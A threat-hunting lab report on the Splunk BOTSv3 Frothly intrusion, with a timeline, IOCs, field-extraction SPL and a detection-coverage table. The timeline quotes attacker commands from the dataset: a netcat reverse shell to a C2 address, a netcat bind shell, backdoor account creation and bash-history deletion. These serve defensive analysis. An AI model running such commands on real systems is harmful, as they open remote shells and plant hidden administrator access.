# H4: Splunk BOTSv3, the Frothly intrusion, and the lab's SPL on real Splunk data

| | |
|---|---|
| Date | 2026-12-15 |
| Data | Splunk Boss of the SOC v3 (BOTSv3, CC0 licence, pre-indexed `botsv3_data_set.tgz`, MD5 `d7ccca99…10eb`), index `botsv3`, 2018-08-20, ~2 million events in 100+ sourcetypes (Windows Security and Sysmon, Stream, osquery, Linux `ps`/`netstat`, CloudTrail, S3 access logs, O365, Cisco ASA) |
| Platform | Splunk Enterprise 10.6.2 (Docker image `splunk/splunk`, trial licence) on KALI01, bound to 127.0.0.1. No add-ons installed, so fields are extracted with `rex`/`spath` in the queries. [CHG-20261215-05](../../ops/changes/CHG-20261215-05.md) |
| Tooling | `python scripts/setup-splunk-bots.py search "SPL"` (REST `search/jobs/export`) |
| Goals | (1) Hunt with SPL in an environment larger than the lab; (2) run the queries in `detections/splunk/` on real Splunk data instead of only generating them with `sigma convert` |
| Times | UTC |

## 1. Hypotheses

| # | Hypothesis | Main query | Result |
|---|---|---|---|
| 1 | PowerShell ran encoded commands (`-enc`), the pattern of rules 100529/100531 | 4688 and Sysmon 1, regex `-(e\|en…\|encodedcommand)\s` | 10 PowerShell Empire launchers on BSTOLL-L, ABUNGST-L, FYODOR-L |
| 2 | A new account was added to a privileged group (rule 100506) | 4720/4732, `Group Name` extracted | `svcvnc` added to Administrators on FYODOR-L |
| 3 | A listening port appeared that was not there at the start of the day (the idea behind rule 100535) | `netstat` and `script:listeningports`: ports first seen more than 10 minutes after the host's first collection | Linux `hoth`: 1337 (root bind shell). Windows: only PCERF-L 5040 (system service, unrelated) |
| 4 | A server runs a process that talks to the known C2 | C2 address across all sourcetypes, then `ps`/osquery | `tomcat8` runs `nc 45.77.53.176 8088` on `hoth` |
| 5 | An S3 bucket was made public | CloudTrail `PutBucketAcl` with an `AllUsers` grant | `frothlywebcode` READ+WRITE for AllUsers for 56 minutes |

## 2. Timeline

| Time | Host | Event | Source |
|---|---|---|---|
| 09:48:19–09:48:22 | mail | "Quarentined email" from `Information Security <it@frothly.com>` (look-alike of `froth.ly`) to ghoppy, bgist, bstoll, fyodor; the body carries the C2 address | `stream:smtp` |
| 09:59:48 | BSTOLL-L | `browser_broker.exe` (Edge) starts `powershell -noP -sta -w 1 -enc SQBmACgAJABQAFMAV…` (PowerShell Empire launcher) | Sysmon 1, 4688 |
| 10:00:54 / 10:01:41 | ABUNGST-L, FYODOR-L | Same launcher, same parent `browser_broker.exe` | Sysmon 1 |
| 10:01:03–10:01:50 | ABUNGST-L, FYODOR-L | DNS and TCP sessions to 45.77.53.176 (until 11:59) | `stream:dns`, `stream:tcp` |
| 10:07:03–10:07:06 | FYODOR-L | Payload read from `HKCU:Software\Microsoft\Windows Update` (value `Update`); `fodhelper.exe` starts PowerShell: UAC bypass | Sysmon 1 |
| 10:08:17 | FYODOR-L | `net user /add svcvnc Password123!` (parent PowerShell) | 4720, Sysmon 1 |
| 10:08:35 | FYODOR-L | `net localgroup administrators svcvnc /add` | 4732 |
| 10:15:27 | FYODOR-L | `WmiPrvSE.exe` (SYSTEM) starts PowerShell `-enc`: execution through WMI | Sysmon 1 |
| 10:47:16 | FYODOR-L | `GET /images/logos.png` to the C2 | `stream:http` |
| 11:13:57 | hoth (192.168.9.30) | `POST /frothlyinventory/integration/saveGangster.action` from 192.168.8.103 (endpoint of the Struts 2 showcase application) | `stream:http` |
| 11:14:02 | hoth | Account `tomcat8`: `/bin/sh` → `nc 45.77.53.176 8088` (reverse shell, ESTABLISHED from 11:14:54) | osquery, `ps`, `netstat` |
| 11:15:01–11:17:00 | hoth | `gcc colonel.c -o colonelnew`, `chmod +x`, `./colonelnew` (local privilege escalation built on the host) | osquery |
| 11:24:44 | hoth | `useradd`: `tomcat7` with **UID=0, GID=0** (second root account) | syslog |
| 11:27:28 | hoth | root: `netcat -v -l -p 1337 -e /bin/bash` (bind shell); `netstat` shows LISTEN 1337 from 11:27:54 | `ps`, `netstat` |
| 11:48:38 | hoth | `rm /usr/share/tomcat8/.bash_history` (trace removal) | osquery |
| 13:01:46 | AWS | `bstoll` `PutBucketAcl` on `frothlywebcode`: AllUsers READ + WRITE (from 107.77.212.175) | CloudTrail |
| 13:02:44 | AWS | Anonymous requester (52.66.146.128) writes `OPEN_BUCKET_PLEASE_FIX.txt` into the bucket | S3 access log |
| 13:57:54 | AWS | Second `PutBucketAcl`: no AllUsers grant | CloudTrail |

Decoded launcher (Base64, UTF-16LE): C2 `https://45.77.53.176:443`, URI `/admin/get.php`, User-Agent `Mozilla/5.0 (Windows NT 6.1; WOW64; Trident/7.0; rv:11.0) like Gecko`, fixed session cookie: the defaults of the PowerShell Empire HTTP listener.

## 3. IOCs

| Type | Value |
|---|---|
| C2 address | 45.77.53.176 (443 Empire, 8088 reverse shell) |
| Sender domain | frothly.com |
| Accounts created | `svcvnc` (FYODOR-L, Administrators), `tomcat7` (hoth, UID 0) |
| Port | 1337/TCP on hoth (bind shell) |
| Files | `colonel.c`, `colonelnew` (hoth); `OPEN_BUCKET_PLEASE_FIX.txt` (S3) |
| Registry | `HKCU\Software\Microsoft\Windows Update`, value `Update` (stored payload) |
| Address | 52.66.146.128 (wrote to the public bucket) |

## 4. The lab's SPL on real data

| File | As written | With field extraction | Note |
|---|---|---|---|
| `powershell-encoded-command.spl` (100529) | 0 | 10 events on 3 hosts (first per host: 09:59:48, 10:00:54, 10:01:41) | Every Empire launcher |
| `privileged-group-member-added.spl` (100506) | 0 | 1 event: FYODOR-L 10:08:35, Administrators | The `svcvnc` change |

Why the unchanged queries return nothing: they use the field names of the Splunk Add-on for Microsoft Windows (`EventCode`, `Image`, `CommandLine`, `TargetUserName`). Without the add-on, Sysmon is raw XML and Security is multi-line text, so those fields do not exist. Extraction used:
```
source="WinEventLog:Microsoft-Windows-Sysmon/Operational"
| rex "<EventID>(?<EventCode>\d+)<" | rex "<Data Name='Image'>(?<Image>[^<]+)"
| rex "<Data Name='CommandLine'>(?<CommandLine>[^<]+)"

source="WinEventLog:Security" (EventCode=4728 OR EventCode=4732 OR EventCode=4756)
| rex "(?s)Group:.*?Group Name:\s+(?<TargetUserName>[^\r\n]+?)\s*[\r\n]"
```
The deployment requirement is recorded in [detections/README.md](../../detections/README.md): the SPL needs the Windows add-on (or equivalent field aliases); check it with a `| stats count` over a known event before enabling it.

## 5. Against the lab's coverage

| Technique in BOTSv3 | Lab detection |
|---|---|
| Encoded PowerShell (T1059.001) | Yes: 100529 (Sysmon 1), 100531 (4688) |
| Account added to Administrators (T1098) | Yes: 100506 |
| Local account created (T1136.001) | Yes: stock Wazuh 60109 (Windows), 5902 (Linux, seen on WEB01 in Phase 2) |
| Second Linux account with **UID 0** | Was: 5902 only (level 8). Now 100560 (useradd with `UID=0`) and 100561 (any change to the list of UID 0 accounts) |
| UAC bypass through `fodhelper.exe` (T1548.002) | Launch: stock 92046/92055 (level 12, confirmed by test). Staging: stock 92305/92306 only when cmd/PowerShell is involved; now 100538 for any other writer of `ms-settings\shell\open\command` |
| Execution through WMI (`WmiPrvSE` → PowerShell, T1047) | Was: stock 92070 level 6 (PowerShell only). Now 100539 (level 12, any shell or script host) |
| Reverse shell from a web service account (T1059.004) | Now 100562: auditd execve of a shell or network tool by www-data or the Juice Shop container user |
| Bind shell on a new port (T1571) | WS01: 100535/100536. Linux: now 100564/100565 (agent command `soclab linux listening ports`) |
| `.bash_history` removed (T1070.003) | Now 100563: auditd key `history_tamper` (delete, rename, truncate) |
| Public S3 bucket (T1530) | Phase 7 (cloud) |

## 6. Conclusion
- First run of the lab's SPL on real Splunk data: the logic is right (it finds every launcher and the privileged group change) but depends on the Windows add-on. That requirement is now documented.
- Comparing listening ports with the start of the day (the idea of 100535) finds the 1337 bind shell in one query without knowing the port.
- The six techniques the lab does not detect (section 5) are the backlog for new rules; UID 0 accounts and reverse shells from the web service come first, since WEB01 plays the same role as `hoth`.
- Follow-up (2026-12-15, CHG-20261215-07): the six gaps now have rules 100538, 100539 and 100560–100565, with Sigma and Splunk versions and 19 test cases, each Linux rule confirmed on live events on WEB01; the S3 case is covered by the Phase 7 CloudTrail rules (100573, 100574).
